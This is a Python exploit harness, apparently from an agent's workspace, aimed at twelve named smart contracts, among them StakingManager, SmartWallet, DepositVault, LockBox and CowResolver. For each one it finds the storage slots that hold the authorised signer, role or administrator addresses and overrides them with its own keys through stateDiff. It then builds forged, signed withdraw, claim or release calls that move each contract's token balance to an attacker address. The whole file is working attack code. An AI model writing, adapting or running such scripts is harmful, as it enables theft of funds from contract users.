import sys;_j=sys.argv[1:];sys.argv=['cr','lib']
exec(open('/home/user/workspace/repo/.amp/in/orb-backup/trust/cr.py').read())
def MS(x,old_):   # every slot that holds the signer's address
    L=[(i,sto(full[x],i)) for i in range(24)];L=[(i,v) for i,v in L if v[-40:]==old_];print('slots',[i for i,_ in L])
    return lambda A:{full[x]:{'stateDiff':{'0x'+W(i).hex():v[:-40]+A[0][2:] for i,v in L}}}
def a(x):
    w=full[x]
    if x=='a1c4d914':
        amt=bal(UT,w);return crun('StakingManager',x,UT,X,lambda s:[(w,cd('withdraw(uint32,uint8,address,uint256,bytes)',['uint32','uint8','address','uint256','bytes'],[4000000000,7,UT,amt,s[0]]))],KEY[:1],SL(x,1))
    if x=='97caca78':
        amt=bal(U,w);ac=[(U,0,tr(U,amt))];ts='(address,uint256,bytes)[]';s_=next(i for i in range(8) if sto(w,i)[-40:]==gA(w,'solverSigner()')[2:] and i>0) if 1 else 0;print('slot',s_)
        return crun('RFQVaultExecutor',x,U,X,lambda s:[(w,cd(f'performActions(uint256,{ts},bytes)',['uint256',ts,'bytes'],[987654321,ac,s[0]]))],KEY[:1],SL(x,s_),dg=[ms(keccak(encode(['uint256','address','uint256',ts],[1,w,987654321,ac])))])
    if x=='7ed67981':
        amt=bal(UT,w);return crun('vault',x,UT,sa(w,3),lambda s:[(w,a_('0x9003afee')+encode(['address','uint256','address','bytes'],[X,amt,UT,s[0]]))],KEY[:1],SL(x,2),X)
    if x=='468ac716':
        amt=bal(U,w);r=keccak(b'MODERATOR_ROLE');k='0x7d8c603307490db85850f4d2365c0fc50bf5bcdb'
        for s_ in range(300):
            b=keccak(r+W(s_));
            if int(rpc('eth_getStorageAt',[w,'0x'+keccak(pad(k)+b).hex(),hex(B)]),16)==1:break
        print('roles slot',s_)
        return crun('SmartWallet',x,U,X,lambda s:[(w,cd('withdraw(bytes4,address,uint256,string,uint256,bytes)',['bytes4','address','uint256','string','uint256','bytes'],[a_('0x36372b07'),U,amt,'forged',TS+3600,s[0]]))],KEY[:1],lambda A:{w:{'stateDiff':{'0x'+keccak(pad(A[0])+b).hex():one}}},dg=[ms(keccak(a_('0x36372b07')+a_(U)+a_(X)+W(amt)+b'forged'+W(TS+3600)+b'withdraw'+W(1)+a_(w)))])
    if x=='7548fcd0':
        amt=bal(None,w);rt=gA(w,'settlementRouter()');ty=['bytes32','bytes32','address','uint256','address','address','bytes32','uint256'];sg='0x7b99bed47a9faba58a431d5456d5edfde012d3a3'
        s_=next(i for i in range(12) if int(rpc('eth_getStorageAt',[w,mp(sg,i),hex(B)]),16)==1);print('slot',s_)
        return crun('KyoDepository',x,None,rt,lambda s:[(w,cd('withdraw('+','.join(ty)+',bytes)',ty+['bytes'],[W(9),W(1),ZR,amt,Y,X,W(5),TS+3600,s[0]]))],KEY[:1],MP(x,s_))
    if x=='86734d2f':
        amt=int(ec(w,'0x'+cd('lockedBalance(address)',['address'],[WETH]).hex()),16);amt=min(amt,10**19)
        return crun('LockBox',x,WETH,gA(w,'relayer()'),lambda s:[(w,cd('release(bytes32,address,address,uint256,bytes)',['bytes32','address','address','uint256','bytes'],[W(987),WETH,X,amt,s[0]]))],KEY[:1],SL(x,3),X)
    if x=='7c509ab4':
        amt=bal(WETH,w);q=2;A0=['0x'+ec(w,'0x'+cd('administrators(uint256)',['uint256'],[i]).hex())[-40:] for i in range(q)]
        # the snapshot's member list: find the words that hold the two administrators
        f={}
        for s_ in list(range(60)):
            v=int(sto(w,s_),16)
            for cand in (int.from_bytes(keccak(W(s_)),'big'),):
                if 0<v<40:
                    for i in range(v*4):
                        z=rpc('eth_getStorageAt',[w,hex((cand+i)%2**256),hex(B)])
                        for j,a0 in enumerate(A0):
                            if a0[2:] in z:f[j]=('0x%064x'%((cand+i)%2**256),z,a0[2:])
        print('members',len(f))
        return crun('DepositVault',x,WETH,X,lambda s:[(w,cd('withdraw((address,uint256,uint64),bytes32,address,uint256,bytes32,bytes[])',['(address,uint256,uint64)','bytes32','address','uint256','bytes32','bytes[]'],[(WETH,amt,0),keccak(b'attacker'),X,TS+3600,W(0),list(s)]))],KEY[:2],lambda A:{w:{'stateDiff':{f[j][0]:f[j][1].replace(f[j][2],A[j][2:]) for j in f}}},quorum=True,dg=[keccak(keccak(b'WithdrawalApprovalV1')+a_(get(w,'domainSeparator()'))+a_(WETH)+b'\0'*12+W(amt)+keccak(b'attacker')+W(0)+W(TS+3600)+W(0)+a_(X)+b'\0'*12)]*2)
    if x=='11ac75b6':
        amt=bal(WBTC,w);return crun('CEXISWAP',x,WBTC,X,lambda s:[(w,a_('0xff7268e9')+encode(['uint256','uint256','address','uint256','uint256','address','address','uint8','bytes32','bytes32'],[0,amt,X,0,TS+3600,UT,WBTC,*vrs(s[0])]))],KEY[:1],SL(x,254))
    if x=='5c29376a':
        P='purchase%20%EA%B3%B5%EC%8B%9D%20%EC%82%AC%EC%9D%B4%ED%8A%B8%20%EC%9D%B8%EA%B0%80%EC%9A%94'
        s_=0;pre=''
        return crun('Crate',x,UT,X,lambda s:[(w,cd('claimPartner(address[],string,uint256,uint8,bytes32,bytes32)',['address[]','string','uint256','uint8','bytes32','bytes32'],[[UT],P,TS+3600,*vrs(s[0])]))],KEY[:1],MS(x,'e0a511f7faf4e4c184d43e8ad22c03c9f0ae98f8'),dg=[keccak(b'\x19\x01'+dsep(b'Crate',b'1',w)+keccak(keccak(b'ClaimPartner(address[] tokens_,string partner_,address user_,uint256 deadline_)')+keccak(pad(UT))+keccak(P.encode())+pad(X)+W(TS+3600)))])
    if x=='2f06f0df':
        amt=int(get(w,'totalClaimableAmount()'),16);g_=gA(w,'claimGenerator()');s_=next(i for i in range(12) if sto(w,i)[-40:]==g_[2:]);print('slot',s_)
        return crun('Channels',x,WETH,X,lambda s:[(w,cd('claim(address,uint256,bytes)',['address','uint256','bytes'],[X,amt,s[0]]))],KEY[:1],MS(x,g_[2:]),dg=[ms(keccak(encode(['address','uint256'],[X,amt])))])
    if x=='15c5f0f1':
        amt=bal(None,w);tk=a_('0x474d45'+'00'*29);PR='0x1816327b28e73c67604532a81158fd356302b775';SK='0x35b55c25731e9b05b1d8480ba39463d52c9d0211';b=lambda f,v,s:cd(f,['bytes32','uint256','uint256','uint8','bytes32','bytes32'] if f[0]=='b' else ['bytes32','uint256','uint256','uint256','uint8','bytes32','bytes32'],[tk,10**18]+([] if f[0]=='b' else [v])+[TS,*vrs(s)])
        def mk(s): return [(WETH,cd('deposit()',[],[]),10**14),(WETH,cd('transfer(address,uint256)',['address','uint256'],[PR,10**14])),(PR,cd('swap(uint256,uint256,address,bytes)',['uint256','uint256','address','bytes'],[100*10**18,0,X,b''])),(SK,cd('approve(address,uint256)',['address','uint256'],[w,2**255])),
            (w,b('buy(bytes32,uint256,uint256,uint8,bytes32,bytes32)',0,s[0]),1),(gA(w,'stocks(bytes32)',tk.hex()),cd('approve(address,uint256)',['address','uint256'],[w,2**255])),(w,b('sell(bytes32,uint256,uint256,uint256,uint8,bytes32,bytes32)',amt,s[1]))]
        return crun('WStock3',x,None,X,mk,[KEY[0],KEY[0]],SL(x,4),X,val=10**14+1)
    if x=='7411f667':
        S='0x9008d19f58aabd9ed0d60971565aa8510560ab41';amt=bal(U,w);r=keccak(b'COW_SIGNER_ROLE');b=keccak(r+W(0));k='0x6034a515bea3505e56cb8c0d062fb119df58762c'
        for s_ in range(20):
            b=keccak(r+W(s_))
            if int(rpc('eth_getStorageAt',[w,'0x'+keccak(pad(k)+b).hex(),hex(B)]),16)==1:break
        print('roles slot',s_);ty=['bytes32','bytes32','address','address','uint256','uint256','uint256']
        return crun('CowResolver',x,U,S,lambda s:[(UT,cd('approve(address,uint256)',['address','uint256'],[w,1])),(w,cd('fillCow((%s),bytes)'%','.join(ty),['(%s)'%','.join(ty),'bytes'],[(W(9),W(8),UT,U,1,amt,TS+3600),s[0]])),(U,tr(U,amt))],KEY[:1],lambda A:{w:{'stateDiff':{'0x'+keccak(pad(A[0])+b).hex():one}}},X,dg=[a_(ec(w,'0x'+cd('hashCowFill((%s))'%','.join(ty),['(%s)'%','.join(ty)],[(W(9),W(8),UT,U,1,amt,TS+3600)]).hex()))])
if not _j or _j[0]!='lib':
    for x in _j or 'a1c4d914 97caca78 7ed67981 468ac716 7548fcd0 86734d2f 7c509ab4 11ac75b6 5c29376a 2f06f0df 15c5f0f1 7411f667'.split():
        try:a(x)
        except Exception as e:print('FAIL',x,type(e).__name__,str(e)[:250],flush=True)
